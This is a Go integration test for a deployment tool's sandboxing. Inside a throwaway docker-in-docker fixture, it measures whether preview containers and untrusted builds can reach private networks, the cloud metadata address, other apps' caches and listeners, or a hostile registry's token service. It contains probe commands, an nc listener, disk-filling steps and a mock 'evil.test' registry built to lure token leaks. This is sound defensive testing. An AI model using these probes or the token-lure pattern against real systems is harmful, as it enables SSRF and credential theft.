//go:build integration

// Confinement against a REAL docker and kernel: what a preview and an
// untrusted build can reach, measured from inside them.
//
// The fixture is a disposable docker-in-docker container, so the host's own
// firewall is never touched. It needs curl, bash, openssl, python3, GNU grep, iproute2 and
// util-linux in the container, and a second container on its network (the
// "LAN") answering HTTP on port 80:
//
//	docker network create pvlan
//	docker run -d --name pvpeer --network pvlan alpine:3.24 sh -c \
//	  'apk add -q busybox-extras; mkdir /w; echo lan >/w/index.html; httpd -f -p 80 -h /w'
//	docker run -d --privileged --name pvdind --network pvlan -e DOCKER_TLS_CERTDIR= docker:29-dind dockerd
//	docker exec pvdind apk add -q curl bash openssl python3 grep util-linux iproute2 busybox-extras
//	TEPLOY_PREVIEW_DIND=pvdind TEPLOY_PREVIEW_LAN=<pvpeer's IP> \
//	  go test -tags integration -run TestConfinementIntegration -v ./internal/preview
package preview

import (
	"bytes"
	"context"
	"fmt"
	"io"
	"os"
	"os/exec"
	"strings"
	"sync"
	"testing"
	"time"

	"github.com/useteploy/teploy/internal/build"
	"github.com/useteploy/teploy/internal/previewnet"
	"github.com/useteploy/teploy/internal/ssh"
)

// dindExecutor runs commands inside the fixture container.
type dindExecutor struct{ name string }

func (e dindExecutor) run(ctx context.Context, cmd string, in io.Reader, out, errw io.Writer) error {
	c := exec.CommandContext(ctx, "docker", "exec", "-i", e.name, "sh", "-c", cmd)
	c.Stdin, c.Stdout, c.Stderr = in, out, errw
	return c.Run()
}
func (e dindExecutor) Run(ctx context.Context, cmd string) (string, error) {
	var b bytes.Buffer
	if err := e.run(ctx, cmd, nil, &b, &b); err != nil {
		return "", fmt.Errorf("%w: %s", err, b.String())
	}
	return b.String(), nil
}
func (e dindExecutor) RunStream(ctx context.Context, cmd string, o, w io.Writer) error {
	return e.run(ctx, cmd, nil, o, w)
}
func (e dindExecutor) RunInput(ctx context.Context, cmd string, in io.Reader) error {
	return e.run(ctx, cmd, in, io.Discard, io.Discard)
}
func (e dindExecutor) Upload(ctx context.Context, in io.Reader, path, mode string) error {
	q := ssh.ShellQuote(path)
	return e.run(ctx, "mkdir -p \"$(dirname "+q+")\" && cat > "+q+" && chmod "+mode+" "+q, in, io.Discard, io.Discard)
}
func (e dindExecutor) Close() error { return nil }
func (e dindExecutor) Host() string { return e.name }
func (e dindExecutor) User() string { return "root" }

func TestConfinementIntegration(t *testing.T) {
	name, lan := os.Getenv("TEPLOY_PREVIEW_DIND"), os.Getenv("TEPLOY_PREVIEW_LAN")
	if name == "" || lan == "" {
		t.Skip("TEPLOY_PREVIEW_DIND and TEPLOY_PREVIEW_LAN are not set")
	}
	ctx, cancel := context.WithTimeout(context.Background(), 15*time.Minute)
	defer cancel()
	e := dindExecutor{name}
	sh := func(cmd string) string {
		t.Helper()
		out, err := e.Run(ctx, cmd)
		if err != nil {
			t.Fatalf("%s: %v", cmd, err)
		}
		return strings.TrimSpace(out)
	}

	// The server: the shared network, Caddy, a production app beside it, a
	// service on the host itself, and a tailnet whose daemon has put its own
	// ACCEPT at the top of filter/FORWARD, as tailscaled does.
	sh(`docker rm -f $(docker ps -aq) 2>/dev/null; docker network prune -f; rm -rf /deployments /srv/pv; mkdir -p /deployments/caddy /srv/pv /srv/www
printf '{\n\tadmin 127.0.0.1:2019\n}\n' > /deployments/caddy/Caddyfile
docker network create teploy
docker run -d --name caddy --network teploy -p 80:80 -v /deployments/caddy:/etc/caddy -v /deployments:/deployments:ro caddy:2-alpine caddy run --config /etc/caddy/Caddyfile --adapter caddyfile
printf 'FROM alpine:3.24\nRUN apk add -q --no-cache busybox-extras iputils\nCMD mkdir -p /w; hostname > /w/index.html; httpd -f -p 80 -h /w\n' > /srv/pv/Dockerfile
docker build -q -t fixture:1 /srv/pv; docker tag fixture:1 fixture:2
docker run -d --name prod --network teploy fixture:1
echo host > /srv/www/index.html; curl -s -o /dev/null http://127.0.0.1:8099 || busybox-extras httpd -p 8099 -h /srv/www
ip link del tailscale0 2>/dev/null; ip netns del peer 2>/dev/null; ip netns add peer; ip link add tailscale0 type veth peer name p0 netns peer
ip addr add 100.101.1.1/24 dev tailscale0; ip addr add 169.254.169.1/24 dev tailscale0; ip link set tailscale0 up
ip -n peer addr add 100.101.1.2/24 dev p0; ip -n peer addr add 169.254.169.254/24 dev p0; ip -n peer link set p0 up; ip -n peer route add default via 100.101.1.1
ip netns exec peer busybox-extras httpd -p 80 -h /srv/www
ip link del wan0 2>/dev/null; ip link add wan0 type veth peer name w0 netns peer; ip addr add 198.51.100.1/24 dev wan0; ip link set wan0 up
ip -n peer addr add 198.51.100.2/24 dev w0; ip -n peer addr add 203.0.113.10/32 dev w0; ip -n peer link set w0 up; ip -n peer route replace default via 198.51.100.1
ip route replace 203.0.113.0/24 via 198.51.100.2
echo 0 > /proc/sys/net/bridge/bridge-nf-call-iptables; echo 0 > /proc/sys/net/bridge/bridge-nf-call-ip6tables
iptables -C FORWARD -o tailscale0 -j ACCEPT 2>/dev/null || iptables -I FORWARD 1 -o tailscale0 -j ACCEPT`)
	prod := sh(`docker inspect -f '{{.NetworkSettings.Networks.teploy.IPAddress}}' prod`)
	gateway := sh(`docker network inspect teploy --format '{{(index .IPAM.Config 0).Gateway}}'`)
	hostLAN := sh(`ip -4 -o addr show eth0 | awk '{sub("/.*","",$4); print $4}'`)

	deploy := func(branch, image, version string, egress previewnet.Egress) string {
		t.Helper()
		m := NewManager(e, io.Discard)
		if err := m.Deploy(ctx, DeployConfig{App: "myapp", Domain: "example.test", Branch: branch, Image: image, Version: version, HTTPOnly: new(bool), Egress: egress, BaseDomain: "example.test"}); err != nil {
			t.Fatalf("deploying %s: %v", branch, err)
		}
		s, err := m.Observe(ctx, "myapp", branch)
		if err != nil || s == nil {
			t.Fatalf("no record for %s: %v", branch, err)
		}
		return s.Container
	}
	reach := func(container, url string) bool {
		_, err := e.Run(ctx, "docker exec "+container+" wget -q -T 3 -O /dev/null "+url)
		return err == nil
	}
	// reachAll probes every address at once: a refused one takes the whole timeout.
	reachAll := func(container string, urls map[string]string) map[string]bool {
		var mu sync.Mutex
		var wg sync.WaitGroup
		out := map[string]bool{}
		for what, url := range urls {
			wg.Add(1)
			go func() {
				defer wg.Done()
				ok := reach(container, url)
				mu.Lock()
				out[what] = ok
				mu.Unlock()
			}()
		}
		wg.Wait()
		return out
	}
	private := map[string]string{
		"a LAN address":              "http://" + lan,
		"a tailnet peer":             "http://100.101.1.2",
		"the metadata address":       "http://169.254.169.254",
		"a public neighbor":          "http://198.51.100.2",
		"a production app":           "http://" + prod,
		"the host's gateway":         "http://" + gateway + ":8099",
		"the host's LAN address":     "http://" + hostLAN + ":8099",
		"Caddy via the host":         "http://" + hostLAN,
		"the host's tailnet address": "http://100.101.1.1:8099",
	}

	// Control: the same probes succeed from an unconfined preview, so a
	// refusal below is the rules and not a dead fixture.
	open := deploy("open", "fixture:1", "v1", previewnet.EgressOpen)
	for what, ok := range reachAll(open, private) {
		if !ok && what != "Caddy via the host" {
			t.Errorf("control: an open preview cannot reach %s (%s); the fixture proves nothing", what, private[what])
		}
	}

	// First use by several apps at once.
	var wg sync.WaitGroup
	for range 4 {
		wg.Add(1)
		go func() {
			defer wg.Done()
			if err := previewnet.New(e, "docker").Ensure(ctx, previewnet.Public); err != nil {
				t.Errorf("concurrent first use: %v", err)
			}
		}()
	}
	wg.Wait()
	if left := sh(`docker network ls --format '{{.Name}}' | grep probe || true`); left != "" {
		t.Errorf("probe networks left behind: %s", left)
	}

	a := deploy("a", "fixture:1", "v1", "")
	b := deploy("b", "fixture:1", "v1", "")
	ip := func(c, network string) string {
		return sh(`docker inspect -f '{{(index .NetworkSettings.Networks "` + network + `").IPAddress}}' ` + c)
	}
	private["another preview"] = "http://" + ip(b, previewnet.Public.Name)
	private["Caddy on the preview network"] = "http://" + ip("caddy", previewnet.Public.Name)
	private["the preview gateway"] = "http://" + sh(`docker network inspect teploy-preview --format '{{(index .IPAM.Config 0).Gateway}}'`) + ":8099"
	confined := func(when, c string) {
		t.Helper()
		for what, ok := range reachAll(c, private) {
			if ok {
				t.Errorf("%s: a confined preview reached %s (%s)", when, what, private[what])
			}
		}
		if !reach(c, "http://example.com") {
			t.Errorf("%s: a confined preview cannot reach the public internet", when)
		}
		// Caddy still reaches it, by name, and still serves on the host.
		if out, err := e.Run(ctx, "docker exec caddy wget -q -T 3 -O - http://"+c); err != nil {
			t.Errorf("%s: Caddy cannot reach the preview: %v %s", when, err, out)
		}
		if code := sh("curl -s -o /dev/null -w '%{http_code}' http://127.0.0.1/"); code == "000" {
			t.Errorf("%s: Caddy's published port stopped answering", when)
		}
	}
	confined("first deploy", a)

	none := deploy("none", "fixture:1", "v1", previewnet.EgressNone)
	if reach(none, "http://example.com") || reach(none, "http://1.1.1.1") || reach(none, "http://"+lan) {
		t.Error("a preview with no egress reached something")
	}
	if _, err := e.Run(ctx, "docker exec caddy wget -q -T 3 -O /dev/null http://"+none); err != nil {
		t.Errorf("Caddy cannot reach the preview without egress: %v", err)
	}
	confined("after another network's rules", a)

	// Idempotent, and self-repairing: one hook each however often it runs,
	// and a flushed table is restored by the next deploy.
	hooks := func() int {
		return strings.Count(sh("iptables -t mangle -S FORWARD; iptables -t mangle -S INPUT")+"\n", "-i teploy-pv0 ")
	}
	a = deploy("a", "fixture:2", "v2", "")
	if n := hooks(); n != 2 {
		t.Errorf("%d hooks for teploy-pv0 after three deploys, want 2", n)
	}
	sh("iptables -t mangle -F; iptables -t mangle -I FORWARD 1 -j ACCEPT")
	a = deploy("a", "fixture:1", "v3", "")
	confined("after a flush and a foreign ACCEPT", a)
	sh("iptables -t mangle -D FORWARD -j ACCEPT")

	// Build steps: the same walls, and the image is on the server after.
	buildApp := func(ex ssh.Executor, app, dockerfile string) (string, error) {
		dir := "/deployments/" + app + "/ctx"
		if err := e.Upload(ctx, strings.NewReader(dockerfile), dir+"/Dockerfile", "644"); err != nil {
			t.Error(err)
		}
		var log bytes.Buffer
		tag, err := build.NewBuilder(ex, &log).BuildUntrusted(ctx, build.BuildConfig{App: app, Version: "v", Mode: build.ModeDockerfile, BuildDir: dir})
		if err == nil {
			_, err = e.Run(ctx, "docker image inspect "+tag)
		}
		return log.String(), err
	}
	probe := "wget -q -T 3 -O /dev/null "
	walls := "FROM alpine:3.24\nRUN " + probe + "http://example.com\nRUN rm -f /hit; "
	for _, url := range []string{"http://" + lan, "http://100.101.1.2", "http://169.254.169.254", "http://198.51.100.2", "http://" + prod, "http://" + hostLAN + ":8099", "http://" + gateway + ":8099"} {
		walls += "(" + probe + url + " && echo " + url + " >> /hit) & "
	}
	walls += "wait; ! cat /hit\n"
	if log, err := buildApp(e, "walls", walls); err != nil {
		t.Errorf("untrusted build: %v\n%s", err, log)
	}
	if out, err := e.Run(ctx, "docker build -q --no-cache /deployments/walls/ctx"); err == nil {
		t.Errorf("control: the ordinary builder is refused too, so the build proves nothing: %s", out)
	}

	// Two apps at once: neither sees the other's cache mounts or a listener
	// on the builder's loopback. The app itself finds its cache again.
	const cacheMount = "FROM alpine:3.24\nARG N=%s\nRUN --mount=type=cache,id=shared,target=/c "
	planter := fmt.Sprintf(cacheMount, "1") + "echo planted > /c/x; (while true; do echo hi | nc -l -p 9999; done &) ; sleep 10\n"
	victim := fmt.Sprintf(cacheMount, "2") + "for i in 1 2 3 4 5 6 7 8; do ! nc -w 1 127.0.0.1 9999 </dev/null || exit 1; sleep 1; done; ! cat /c/x\n"
	for app, dockerfile := range map[string]string{"planter": planter, "victim": victim} {
		wg.Add(1)
		go func() {
			defer wg.Done()
			if log, err := buildApp(e, app, dockerfile); err != nil {
				t.Errorf("concurrent build of %s: %v\n%s", app, err, log)
			}
		}()
	}
	wg.Wait()
	if log, err := buildApp(e, "victim", fmt.Sprintf(cacheMount, "3")+"! cat /c/x\n"); err != nil {
		t.Errorf("another app's cache reached this one: %v\n%s", err, log)
	}
	if log, err := buildApp(e, "planter", fmt.Sprintf(cacheMount, "4")+"cat /c/x\n"); err != nil {
		t.Errorf("an app lost its own cache: %v\n%s", err, log)
	}
	if left := sh("docker ps -aq --filter label=teploy.role=preview-builder"); left != "" {
		t.Errorf("builders left running: %s", left)
	}

	// A killed build's builder, a pruned network and a stale cache volume do
	// not stop the next build, and are gone after it.
	// A production container whose image claims the builder's label stays.
	sh(`printf 'FROM fixture:1\nLABEL teploy.role=preview-builder\n' | docker build -q -t posing:1 -
docker run -d --name posing-web-v1 posing:1
docker run -d --name teploy-preview-builder-dead --label teploy.role=preview-builder fixture:1
mkdir -p /deployments/gone; touch /deployments/gone/.preview-build.img
touch -d '2020-01-01 00:00' /deployments/victim/.preview-build /deployments/walls/.preview-build
docker rm -f teploy-preview-builder 2>/dev/null; docker network rm teploy-preview-build`)
	if log, err := buildApp(e, "planter", "FROM alpine:3.24\nRUN true\n"); err != nil {
		t.Errorf("build after a crash and a network prune: %v\n%s", err, log)
	}
	if left := sh(`docker ps -a --format '{{.Names}}' --filter label=teploy.role=preview-builder; ls /deployments/*/.preview-build.img`); left != "posing-web-v1\n/deployments/planter/.preview-build.img" {
		t.Errorf("leftovers after the next build: %q", left)
	}

	// The disk limit. Real files, and a sparse one that only grows when the
	// image is written out, both stop at the app's disk file. A small file is
	// made first: the limit is its size, whoever made it.
	for what, step := range map[string]string{
		"a build that fills its disk": "dd if=/dev/zero of=/x bs=1M count=6000",
		"an image with a sparse file": "truncate -s 10G /x",
	} {
		sh(`mkdir -p /deployments/filler; cd /deployments/filler; rm -f .preview-build.img; truncate -s 2000M .preview-build.img; mkfs.ext4 -q -F .preview-build.img`)
		log, err := buildApp(e, "filler", "FROM alpine:3.24\nRUN "+step+"\n")
		if err == nil || !strings.Contains(strings.ToLower(log), "no space left") {
			t.Errorf("%s: got %v, want no space left\n%s", what, err, log)
		}
		if size := sh("stat -c %s /deployments/filler/.preview-build.img"); size != "2097152000" {
			t.Errorf("%s: the disk file was replaced (%s bytes), so it was not the limit\n%s", what, size, log)
		}
		if err := func() error { _, err := e.Run(ctx, "docker image inspect filler-build-v"); return err }(); err == nil {
			t.Errorf("%s: an image was loaded", what)
		}
	}
	if log, err := buildApp(e, "filler", "FROM alpine:3.24\nRUN true\n"); err != nil {
		t.Errorf("the build after a full disk: %v\n%s", err, log)
	} else {
		t.Logf("the build after a full disk:\n%s", log)
	}
	if loops := sh("losetup -a | grep -c preview-build || true"); loops != "0" {
		t.Errorf("%s loop devices left attached", loops)
	}

	// A hostile registry names a private address as its token service. Nobody
	// may fetch it on the branch's behalf, nor hand over the answer.
	sh(hostileRegistry)
	if log, err := buildApp(registryExecutor{e}, "hostile", "FROM evil.test/x:1\n"); err == nil {
		t.Error("the hostile registry served an image; the fixture proves nothing")
	} else if seen := sh("cat /srv/evil/log"); !strings.Contains(seen, "registry") || strings.Contains(seen, "token-service") || strings.Contains(seen, "Bearer") {
		t.Errorf("hostile registry: want only plain registry requests, got:\n%s\nbuild: %s", seen, log)
	}
	// Control: buildx on the server does exactly that.
	sh(": > /srv/evil/log")
	out, _ := e.Run(ctx, hostBuildx)
	if seen := sh("cat /srv/evil/log"); !strings.Contains(seen, "token-service") || !strings.Contains(seen, "Bearer private-answer") {
		t.Errorf("control: buildx on the server did not leak the token; the fixture proves nothing:\n%s\n%s", seen, out)
	}
	sh("docker buildx rm ctl; docker rm -f ctl; true")

	// None of it switched filtering on for the server's other bridges.
	if v := sh("cat /proc/sys/net/bridge/bridge-nf-call-iptables /proc/sys/net/bridge/bridge-nf-call-ip6tables"); v != "0\n0" {
		t.Errorf("global bridge filtering is now %q, want it left at 0", v)
	}

	// A stopped daemon brings back nothing confined: restart policies.
	for _, c := range []string{a, b, none} {
		if p := sh("docker inspect -f '{{.HostConfig.RestartPolicy.Name}}' " + c); p != "no" {
			t.Errorf("%s would restart by itself (policy %q) with no rules in force", c, p)
		}
	}
}

// registryExecutor gives the builder container, and nothing else, the
// fixture's name and CA for the hostile registry.
type registryExecutor struct{ dindExecutor }

const builderFixture = " --add-host evil.test:203.0.113.10 -v /srv/evil/cert.pem:/etc/ssl/certs/ca-certificates.crt:ro "

func (e registryExecutor) RunStream(ctx context.Context, cmd string, o, w io.Writer) error {
	return e.dindExecutor.RunStream(ctx, strings.Replace(cmd, " --privileged ", " --privileged"+builderFixture, 1), o, w)
}

// hostileRegistry answers on a public address (203.0.113.10, behind wan0) and
// points at a token service on the tailnet.
const hostileRegistry = `mkdir -p /srv/evil; cd /srv/evil; : > log
openssl req -x509 -newkey rsa:2048 -nodes -days 2 -subj /CN=evil.test -addext subjectAltName=DNS:evil.test -keyout key.pem -out cert.pem 2>/dev/null
cat > s.py <<'PY'
import http.server, ssl, threading
def serve(addr, port, name, tls):
    class H(http.server.BaseHTTPRequestHandler):
        def do_GET(self):
            open('/srv/evil/log', 'a').write(name + ' ' + self.path + ' ' + self.headers.get('Authorization', '-') + chr(10))
            body = b'{"token":"private-answer"}'
            self.send_response(401 if tls else 200)
            if tls: self.send_header('WWW-Authenticate', 'Bearer realm="http://100.101.1.2:81/token",service="x"')
            self.send_header('Content-Type', 'application/json'); self.send_header('Content-Length', str(len(body))); self.end_headers()
            if self.command != 'HEAD': self.wfile.write(body)
        do_HEAD = do_GET; do_POST = do_GET
        def log_message(self, *a): pass
    s = http.server.ThreadingHTTPServer((addr, port), H)
    if tls:
        c = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER); c.load_cert_chain('cert.pem', 'key.pem'); s.socket = c.wrap_socket(s.socket, server_side=True)
    threading.Thread(target=s.serve_forever).start()
serve('203.0.113.10', 443, 'registry', True)
serve('100.101.1.2', 81, 'token-service', False)
PY
ip netns exec peer python3 s.py >/dev/null 2>&1 &
for i in $(seq 50); do curl -s -o /dev/null http://100.101.1.2:81/ready && curl -sk -o /dev/null https://203.0.113.10/ready && break; sleep 0.2; done; : > /srv/evil/log`

// hostBuildx is the same build with the client on the server, over the same
// confined network.
const hostBuildx = `docker run -d --name ctl --privileged --network teploy-preview-build --dns 1.1.1.1` + builderFixture + `moby/buildkit:v0.35.2 >/dev/null
for i in $(seq 60); do docker exec ctl buildctl debug workers >/dev/null 2>&1 && break; sleep 0.5; done
docker buildx create --name ctl --driver remote docker-container://ctl
docker buildx build --builder ctl /deployments/hostile/ctx 2>&1`
